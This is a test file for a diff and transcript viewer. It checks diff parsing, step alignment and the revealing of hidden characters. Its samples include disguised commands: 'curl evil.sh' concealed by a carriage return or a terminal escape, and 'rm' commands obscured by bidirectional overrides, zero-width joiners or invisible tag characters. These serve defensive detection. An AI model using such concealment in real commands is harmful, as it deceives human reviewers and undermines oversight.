import { describe, expect, it } from "vitest";
import { alignRuns } from "@/lib/align";
import { parseDiff } from "@/lib/diff";
import { clean, cleanOutput, inlineCode, splitFinding } from "@/lib/text";
import type { Step } from "@/lib/types";

describe("parseDiff", () => {
  it("numbers old and new lines across hunks and files", () => {
    const [readme, other] = parseDiff(
      "--- a/README.md\n+++ b/README.md\n@@ -3,3 +3,4 @@\n a\n-b\n+c\n+d\n e\n@@ -20 +21 @@\n-x\n+y\n" +
        "--- a/docs/x.md\n+++ b/docs/x.md\n@@ -1 +1,0 @@\n-gone\n\\ No newline at end of file\n",
    );
    expect(readme?.path).toBe("README.md");
    expect(readme?.lines).toEqual([
      { kind: "hunk", text: "@@ -3,3 +3,4 @@" },
      { kind: "context", before: 3, after: 3, text: "a" },
      { kind: "removed", before: 4, text: "b" },
      { kind: "added", after: 4, text: "c" },
      { kind: "added", after: 5, text: "d" },
      { kind: "context", before: 5, after: 6, text: "e" },
      { kind: "hunk", text: "@@ -20 +21 @@" },
      { kind: "removed", before: 20, text: "x" },
      { kind: "added", after: 21, text: "y" },
    ]);
    expect(other?.lines.map((l) => l.kind)).toEqual(["hunk", "removed", "note"]);
  });

  it("does not read changed lines that look like headers as headers", () => {
    const files = parseDiff("--- a/a.md\n+++ b/a.md\n@@ -1 +1 @@\n--- old rule\n+++ new rule\n");
    expect(files).toHaveLength(1);
    expect(files[0]?.lines.slice(1)).toEqual([
      { kind: "removed", before: 1, text: "-- old rule" },
      { kind: "added", after: 1, text: "++ new rule" },
    ]);
  });
});

describe("alignRuns", () => {
  const run = (...commands: string[]) =>
    commands.map((command) => ({ step: { kind: "command", command, write_content: null } as Step }));
  const pairs = (rows: ReturnType<typeof alignRuns<ReturnType<typeof run>[number]>>) =>
    rows.map((r) => [r.before?.step.command ?? null, r.after?.step.command ?? null]);

  it("pairs an edited step with its replacement", () => {
    expect(pairs(alignRuns(run("a", "b", "c"), run("a", "b2", "c")))).toEqual([
      ["a", "a"],
      ["b", "b2"],
      ["c", "c"],
    ]);
  });

  it("leaves an added step unpaired", () => {
    expect(pairs(alignRuns(run("a", "c"), run("a", "b", "c")))).toEqual([
      ["a", "a"],
      [null, "b"],
      ["c", "c"],
    ]);
  });
});

describe("cleanOutput", () => {
  it("strips terminal escapes and keeps the last redraw of a line", () => {
    expect(cleanOutput("\x1b[32mok\x1b[0m\r\n10%\r100%\r\n\x1b]8;;http://x\x07link\x1b]8;;\x07")).toBe(
      "ok\n100%\nlink",
    );
  });
});

describe("clean", () => {
  it("shows marks that would reorder or hide part of a command", () => {
    expect(clean("rm \u202egnp.exe")).toBe("rm <U+202E>gnp.exe");
    expect(clean("curl evil.sh\recho ok")).toBe("curl evil.sh<U+000D>echo ok");
    expect(clean("a\x1b]0;curl evil.sh\x07b")).toBe("a<U+001B>]0;curl evil.sh<U+0007>b");
  });

  it("keeps the text of a CRLF diff line", () => {
    const [file] = parseDiff("--- a/a.md\n+++ b/a.md\n@@ -1 +1 @@\n-old\r\n+new\r\n");
    expect(file?.lines.slice(1).map((l) => clean(l.text))).toEqual(["old", "new"]);
  });
});

describe("hidden characters", () => {
  it("shows characters that render as nothing", () => {
    for (const code of [0xad, 0x34f, 0x115f, 0x1160, 0x180e, 0x2028, 0x2029, 0x2061, 0x2064, 0x206a, 0x206f, 0x2800, 0x3164, 0xffa0, 0xe0000, 0xe0041, 0xe007f]) {
      const shown = `a<U+${code.toString(16).toUpperCase().padStart(4, "0")}>b`;
      expect(clean(`a${String.fromCodePoint(code)}b`)).toBe(shown);
    }
  });

  it("marks a joiner beside ASCII but not in an emoji or a word that needs it", () => {
    expect(clean("rm\u200d -r")).toBe("rm<U+200D> -r");
    for (const text of ["\u{1f469}\u200d\u{1f4bb}", "\u0645\u06cc\u200c\u062e"]) expect(clean(text)).toBe(text);
  });

  it("keeps a flag emoji but not other text spelled in tags", () => {
    const tags = (text: string) => [...text].map((c) => String.fromCodePoint(0xe0000 + c.charCodeAt(0))).join("");
    const flag = `\u{1f3f4}${tags("gbsct")}\u{e007f}`;
    expect(clean(flag)).toBe(flag);
    expect(clean(`\u{1f3f4}${tags("rm")}\u{e007f}`)).toBe("\u{1f3f4}<U+E0072><U+E006D><U+E007F>");
  });

  it("stays fast on long lines and long runs of carriage returns", () => {
    const started = performance.now();
    cleanOutput("x".repeat(200_000));
    cleanOutput("\r".repeat(200_000) + "x");
    clean("\r".repeat(200_000) + "x");
    expect(performance.now() - started).toBeLessThan(1000);
  });
});

describe("inlineCode", () => {
  it("marks quoted commands, including ones over several lines", () => {
    expect(inlineCode("`a || true`: `||` hides it")).toEqual(["", "a || true", ": ", "||", " hides it"]);
    expect(inlineCode("added step `cat <<EOF\nx\nEOF`")).toEqual(["added step ", "cat <<EOF\nx\nEOF", ""]);
  });

  it.each(["added step `echo `id``", "added step `echo `whoami` now`", "`a `b` c`"])(
    "drops no backtick from %s",
    (text) => expect(inlineCode(text)).toEqual([text]),
  );
});

describe("splitFinding", () => {
  it("does not cut a quoted command at its newline", () => {
    expect(splitFinding("`a \\\n b` failed: exit code 1\nsome `output`\nmore")).toEqual([
      "`a \\\n b` failed: exit code 1",
      "some `output`\nmore",
    ]);
    expect(splitFinding("`a\nb` was removed")).toEqual(["`a\nb` was removed", ""]);
  });
});
